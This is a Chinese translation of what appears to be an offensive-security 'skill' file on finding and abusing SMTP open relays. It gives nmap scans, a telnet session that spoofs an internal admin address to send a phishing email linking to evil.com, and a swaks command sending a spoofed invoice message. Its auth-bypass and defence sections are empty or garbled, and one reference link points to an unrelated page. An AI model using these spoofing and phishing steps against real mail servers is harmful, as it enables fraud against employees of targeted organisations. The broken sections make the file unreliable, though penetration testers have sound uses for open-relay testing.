---
name: smtp-open-relay-abuse
title: SMTP 开放中继滥用
description: 识别并利用 SMTP 开放中继。本技能讲授如何测试邮件服务器，判断其是否无论发件人或收件人域名如何都会处理邮件投递，从而使攻击者能够伪造内部地址并绕过基础的反钓鱼控制。
platforms: [all]
severity_hint: 按实际影响评估（原难度：beginner）
tags: [smtp, open-relay, phishing, spoofing, network-pentesting, email-security]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/network/smtp-open-relay-abuse/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# SMTP 开放中继滥用

## 使用场景
- 在审计组织网络边界并发现暴露的 SMTP 服务（25、465、587 端口）时。
- 用于在红队演练中演示配置错误的邮件服务器如何被用于匿名垃圾邮件，或用于高效的内部伪造钓鱼活动。


## 前置条件
- 对目标子网的网络访问权限（VPN、跳板或直连）
- 已安装 Nmap 及相关网络扫描工具
- 理解 TCP/IP、常见协议与网络分段
- 攻击机上具有 root/管理员权限以进行原始套接字操作

## 工作流程

### 阶段 1：识别开放的 SMTP 端口

```bash
# nmap -p 25,465,587 --open -sV IP_ADDRESS

# nmap -p 25 --script smtp-open-relay IP_ADDRESS
```

### 阶段 2：通过 Telnet 手动验证

```text
# telnet IP_ADDRESS 25

# HELO attacker.local

# MAIL FROM:<admin@targetcompany.com>

# RCPT TO:<employee@targetcompany.com>

# DATA
Subject: Critical IT Update
From: admin@targetcompany.com
To: employee@targetcompany.com

Please click the following link to secure your account: http://evil.com/login
.
# QUIT
```

### 阶段 3：使用 SWAKS 自动化利用

```bash
# swaks --to employee@targetcompany.com --from admin@targetcompany.com --server IP_ADDRESS --body "Please review the attached document." --header "Subject: Invoice Overdue"
```

### 阶段 4：利用扩展 SMTP（ESMTP）与认证绕过

```text
# ```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Connect SMTP ] --> B{Accepts RCPT ]}
    B -->|Yes| C[Open Relay ]
    B -->|No| D[Check Auth ]
    C --> E[Send Phish gently ]
```

## 🔵 蓝队检测与防御
- **要求认证**：**网络过滤（防火墙）**：**域名验证（SPF/DKIM/DMARC）**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
SMTP 开放中继滥用 — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- OWASP：[Testing for SMTP Open Relay](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/03-Identity_Management_Testing/01-Test_Role_Definitions)
- Nmap Script：[smtp-open-relay](https://nmap.org/nsedoc/scripts/smtp-open-relay.html)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/network/smtp-open-relay-abuse/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
